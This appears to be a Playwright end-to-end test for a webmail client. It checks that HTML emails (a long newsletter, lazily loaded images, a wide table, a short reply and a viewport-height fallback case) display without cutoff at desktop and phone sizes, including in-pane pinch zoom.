test('handles real-world HTML email corpus (long, slow/lazy images, wide tables, short, phone pinch zoom, fallback) with zero cutoff', async ({
  page,
  context,
  origin,
  fakeMail,
}) => {
  await post(context, origin, '/auth/setup', admin);
  await setPreferences(context, origin, {
    mail_mark_read_delay: 'manual',
    mail_layout: 'right_split',
    mail_conversation_grouping: true,
  });

  const tallPNG = createSolidPNG(600, 360);
  const widePNG = createSolidPNG(480, 260);
  let htmlFetchCount = 0;

  // Intercept proxied remote images with deliberate delay so slow/lazy image
  // re-measurement is tested end-to-end without leaving the local instance.
  await page.route('**/api/v1/mail/remote-image**', async (route) => {
    const url = new URL(route.request().url());
    const target = url.searchParams.get('url') ?? '';
    await new Promise((resolve) => setTimeout(resolve, target.includes('lazy') ? 350 : 250));
    await route.fulfill({
      status: 200,
      body: target.includes('wide') ? widePNG : tallPNG,
      headers: {
        'Content-Type': 'image/png',
        'Cross-Origin-Resource-Policy': 'cross-origin',
        'X-Content-Type-Options': 'nosniff',
      },
    });
  });

  page.on('request', (req) => {
    if (/\/api\/v1\/mail\/messages\/[^/]+\/html(\?|$)/.test(new URL(req.url()).pathname)) {
      htmlFetchCount += 1;
    }
  });

  const corpusMessages = [
    {
      subject: 'Corpus 1: Long Newsletter',
      id: '<corpus-long@studio.example>',
      date: hoursAgo(1),
      htmlBody:
        '<h1>Weekly Engineering Digest</h1>' +
        longParagraphs('Digest section', 65) +
        '<p id="corpus-long-end">END_OF_LONG_NEWSLETTER</p>',
    },
    {
      subject: 'Corpus 2: Slow and Lazy Images',
      id: '<corpus-slow-img@studio.example>',
      date: hoursAgo(2),
      htmlBody:
        '<h1>Photo Story</h1>' +
        '<p>Opening paragraph before hero photo.</p>' +
        '<p><img src="https://cdn.studio.example/hero-1.png" alt="Hero 1"></p>' +
        longParagraphs('Story copy', 18) +
        '<p><img src="https://cdn.studio.example/hero-lazy.png" loading="lazy" alt="Lazy Hero"></p>' +
        '<p id="corpus-slow-img-end">END_OF_SLOW_IMAGE_STORY</p>',
    },
    {
      subject: 'Corpus 3: Wide Fixed Table',
      id: '<corpus-wide-table@studio.example>',
      date: hoursAgo(3),
      htmlBody:
        '<h1>Quarterly Statement</h1>' +
        '<table width="920" cellpadding="12" cellspacing="0" border="1" style="width:920px;table-layout:fixed">' +
        '<tr>' +
        '<td style="width:300px">Left summary column with account details</td>' +
        '<td style="width:320px">Center breakdown column with line items</td>' +
        '<td id="corpus-wide-right" style="width:300px">Right-most column total: $4,280.00</td>' +
        '</tr></table>' +
        longParagraphs('Wide table footnote', 55) +
        '<p id="corpus-wide-end">END_OF_WIDE_TABLE</p>',
    },
    {
      subject: 'Corpus 4: Short Two-Line Mail',
      id: '<corpus-short@studio.example>',
      date: hoursAgo(4),
      htmlBody:
        '<p>Thanks, looks great!</p><p id="corpus-short-end">— Maya</p>',
      attachmentNames: ['receipt.txt'],
    },
    {
      subject: 'Corpus 5: Viewport Height Loop Fallback',
      id: '<corpus-vh-fallback@studio.example>',
      date: hoursAgo(5),
      htmlBody:
        '<div style="min-height:100vh"><h1>Hero section</h1></div>' +
        '<p id="corpus-vh-end">FULL_MESSAGE_FALLBACK_SENTINEL</p>',
    },
  ];

  for (const msg of corpusMessages) {
    await fakeMail.deliverMessage({
      subject: msg.subject,
      body: '',
      date: msg.date,
      raw: makeHTMLMessage({
        subject: msg.subject,
        messageID: msg.id,
        date: msg.date,
        htmlBody: msg.htmlBody,
        attachmentNames: msg.attachmentNames,
      }),
    });
  }

  const account = await connectLocalBridgeMailAccount(context, origin, fakeMail, { name: 'Personal' });
  await waitForSubjects(
    context,
    origin,
    account.id,
    corpusMessages.map((m) => m.subject),
  );

  // Run the core corpus across both desktop and phone viewports.
  for (const viewport of [
    { width: 1280, height: 800 },
    { width: 390, height: 844 },
  ]) {
    const isPhone = viewport.width < 768;
    await openMailWithConfig(page, context, origin, {
      viewport,
      preferences: { mail_layout: 'right_split', mail_conversation_grouping: true },
    });

    const openCorpusRow = async (subject: string) => {
      if (isPhone) {
        const backBtn = page.getByRole('button', { name: /Back to/i });
        if (await backBtn.isVisible().catch(() => false)) {
          await backBtn.click();
        }
      }
      await page.getByTestId('mail-list-pane').getByRole('button', { name: new RegExp(subject) }).click();
    };

    // 1. Long newsletter: last line reachable by single scroll, zero nested scrollbar, zero cutoff.
    await openCorpusRow('Corpus 1: Long Newsletter');
    await expectSingleScrollAutoSizedHTML(page, { lastLineSelector: '#corpus-long-end' });

    // 2. Slow & lazy images: load images, confirm dynamic height growth without extra /html fetches,
    //    and confirm last line is reachable with zero cutoff after all images decode.
    await openCorpusRow('Corpus 2: Slow and Lazy Images');
    const readingPane = page.getByTestId('mail-reading-pane');
    await expectSingleScrollAutoSizedHTML(page, { lastLineSelector: '#corpus-slow-img-end' });
    const heightBeforeImages = await readingPane
      .getByTestId('mail-html-stage')
      .evaluate((el) => Math.round(el.getBoundingClientRect().height));

    await readingPane.getByTestId('mail-load-images').click();
    await expect(readingPane.getByTestId('mail-remote-notice')).toHaveCount(0);
    const fetchesAfterLoadClick = htmlFetchCount;

    // Scroll down to trigger lazy image if deferred, wait for both images to decode and stage to grow.
    await page.evaluate(() => {
      const body = document.querySelector<HTMLElement>('.mail-reader-body');
      if (body) body.scrollTop = body.scrollHeight;
    });
    const slowFrame = page.frameLocator('[data-testid=mail-html-frame]');
    await expect.poll(() => slowFrame.locator('img').nth(0).evaluate((img: HTMLImageElement) => img.naturalHeight)).toBe(360);
    await expect.poll(() => slowFrame.locator('img').nth(1).evaluate((img: HTMLImageElement) => img.naturalHeight)).toBe(360);
    await expect
      .poll(() =>
        readingPane
          .getByTestId('mail-html-stage')
          .evaluate((el) => Math.round(el.getBoundingClientRect().height)),
      )
      .toBeGreaterThan(heightBeforeImages + 200);
    expect(htmlFetchCount).toBe(fetchesAfterLoadClick);
    await expectSingleScrollAutoSizedHTML(page, { lastLineSelector: '#corpus-slow-img-end' });

    // 3. Wide fixed-width table: scaled down to fit pane width with zero horizontal overflow and zero cutoff.
    await openCorpusRow('Corpus 3: Wide Fixed Table');
    await expectSingleScrollAutoSizedHTML(page, { lastLineSelector: '#corpus-wide-end' });
    const wideMetrics = await page.evaluate(() => {
      const stage = document.querySelector<HTMLElement>('[data-testid="mail-html-stage"]');
      const iframe = document.querySelector<HTMLIFrameElement>('[data-testid="mail-html-frame"]');
      const rightCell = iframe?.contentDocument?.querySelector<HTMLElement>('#corpus-wide-right');
      if (!stage || !iframe || !rightCell) return null;
      const scale = Number.parseFloat(stage.dataset.scale || '1');
      const stageRect = stage.getBoundingClientRect();
      const iframeRect = iframe.getBoundingClientRect();
      const cellRect = rightCell.getBoundingClientRect();
      const visualCellRight = iframeRect.left + cellRect.right * scale;
      return {
        scale,
        rightCellFits: visualCellRight <= stageRect.right + 2,
      };
    });
    expect(wideMetrics).not.toBeNull();
    expect(wideMetrics!.scale).toBeLessThan(1);
    expect(wideMetrics!.rightCellFits).toBe(true);

    // 3b. On phone, custom in-pane pinch-to-zoom zooms only the email while the
    //     back button and bottom action bar stay strictly at 1x.
    if (isPhone) {
      const chromeBefore = await page.evaluate(() => {
        const back = document.querySelector<HTMLElement>('.mail-back-button')?.getBoundingClientRect();
        const bar = document.querySelector<HTMLElement>('.mail-phone-bar')?.getBoundingClientRect();
        const stage = document.querySelector<HTMLElement>('[data-testid="mail-html-stage"]')?.getBoundingClientRect();
        return {
          backHeight: back ? Math.round(back.height) : 0,
          barHeight: bar ? Math.round(bar.height) : 0,
          barBottom: bar ? Math.round(bar.bottom) : 0,
          stageHeight: stage ? Math.round(stage.height) : 0,
        };
      });

      await page.evaluate(() => {
        const iframe = document.querySelector<HTMLIFrameElement>('[data-testid="mail-html-frame"]');
        const fdoc = iframe?.contentDocument;
        const win = fdoc?.defaultView;
        if (!fdoc || !win || !fdoc.body) throw new Error('missing iframe doc');
        const makeTouch = (id: number, x: number, y: number) =>
          new Touch({
            identifier: id,
            target: fdoc.body,
            clientX: x,
            clientY: y,
            screenX: x,
            screenY: y,
          });
        const t0Start = makeTouch(0, 120, 200);
        const t1Start = makeTouch(1, 220, 200);
        fdoc.dispatchEvent(
          new TouchEvent('touchstart', {
            touches: [t0Start, t1Start],
            targetTouches: [t0Start, t1Start],
            changedTouches: [t0Start, t1Start],
            bubbles: true,
            cancelable: true,
          }),
        );
        const t0Move = makeTouch(0, 70, 200);
        const t1Move = makeTouch(1, 270, 200);
        fdoc.dispatchEvent(
          new TouchEvent('touchmove', {
            touches: [t0Move, t1Move],
            targetTouches: [t0Move, t1Move],
            changedTouches: [t0Move, t1Move],
            bubbles: true,
            cancelable: true,
          }),
        );
        fdoc.dispatchEvent(
          new TouchEvent('touchend', {
            touches: [],
            targetTouches: [],
            changedTouches: [t0Move, t1Move],
            bubbles: true,
            cancelable: true,
          }),
        );
      });

      await expect(readingPane.getByTestId('mail-html-zoom-reset')).toBeVisible();
      const zoomedMetrics = await page.evaluate(() => {
        const doc = document.documentElement;
        const stage = document.querySelector<HTMLElement>('[data-testid="mail-html-stage"]');
        const back = document.querySelector<HTMLElement>('.mail-back-button')?.getBoundingClientRect();
        const bar = document.querySelector<HTMLElement>('.mail-phone-bar')?.getBoundingClientRect();
        return {
          zoom: Number.parseFloat(stage?.dataset.zoom || '1'),
          stageHeight: stage ? Math.round(stage.getBoundingClientRect().height) : 0,
          docOverflowX: doc.scrollWidth - doc.clientWidth,
          backHeight: back ? Math.round(back.height) : 0,
          barHeight: bar ? Math.round(bar.height) : 0,
          barBottom: bar ? Math.round(bar.bottom) : 0,
        };
      });
      expect(zoomedMetrics.zoom).toBeGreaterThan(1.5);
      expect(zoomedMetrics.stageHeight).toBeGreaterThan(chromeBefore.stageHeight + 50);
      expect(zoomedMetrics.docOverflowX).toBe(0);
      expect(zoomedMetrics.backHeight).toBe(chromeBefore.backHeight);
      expect(zoomedMetrics.barHeight).toBe(chromeBefore.barHeight);
      expect(zoomedMetrics.barBottom).toBe(chromeBefore.barBottom);

      await readingPane.getByTestId('mail-html-zoom-reset').click();
      await expect(readingPane.getByTestId('mail-html-zoom-reset')).toHaveCount(0);
      await expect(readingPane.getByTestId('mail-html-stage')).toHaveAttribute('data-zoom', '1.0000');
    }

    // 4. Short two-line email: hugs measured content height, attachments sit right underneath.
    await openCorpusRow('Corpus 4: Short Two-Line Mail');
    await expectSingleScrollAutoSizedHTML(page, {
      lastLineSelector: '#corpus-short-end',
      expectOverflowScroll: false,
    });
    const shortMetrics = await page.evaluate(() => {
      const stage = document.querySelector<HTMLElement>('[data-testid="mail-html-stage"]');
      const attachments = document.querySelector<HTMLElement>('[data-testid="mail-attachments"]');
      if (!stage || !attachments) return null;
      const stageRect = stage.getBoundingClientRect();
      const attachRect = attachments.getBoundingClientRect();
      return {
        stageHeight: Math.round(stageRect.height),
        gapToAttachments: Math.round(attachRect.top - stageRect.bottom),
      };
    });
    expect(shortMetrics).not.toBeNull();
    expect(shortMetrics!.stageHeight).toBeLessThan(220);
    expect(shortMetrics!.gapToAttachments).toBeGreaterThanOrEqual(0);
    expect(shortMetrics!.gapToAttachments).toBeLessThan(48);
  }

  // 5. Fallback notice on measurement failure / unresolvable overflow: shows ONLY on failure,
  //    never adds an inner scrollbar, and "View full message." opens the message in a new tab.
  await openMailWithConfig(page, context, origin, {
    viewport: { width: 1280, height: 800 },
    preferences: { mail_layout: 'right_split', mail_conversation_grouping: true },
  });
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Corpus 5: Viewport Height Loop Fallback/ }).click();
  const readingPane = page.getByTestId('mail-reading-pane');
  const cutoffNotice = readingPane.getByTestId('mail-html-cutoff-notice');
  await expect(cutoffNotice).toBeVisible();
  await expect(cutoffNotice).toContainText('This message may be cut off.');
  await expect(cutoffNotice).toContainText('View full message.');

  // Still never shows a nested scrollbar even on failure.
  const overflowStyle = await page.evaluate(() => {
    const iframe = document.querySelector<HTMLIFrameElement>('[data-testid="mail-html-frame"]');
    const fdocEl = iframe?.contentDocument?.documentElement;
    return fdocEl ? getComputedStyle(fdocEl).overflowY : '';
  });
  expect(overflowStyle).toBe('hidden');

  const [fullTab] = await Promise.all([
    context.waitForEvent('page'),
    readingPane.getByTestId('mail-html-view-full').click(),
  ]);
  await fullTab.waitForLoadState('domcontentloaded');
  await expect(fullTab.locator('#corpus-vh-end')).toHaveText('FULL_MESSAGE_FALLBACK_SENTINEL');
  await fullTab.close();
});
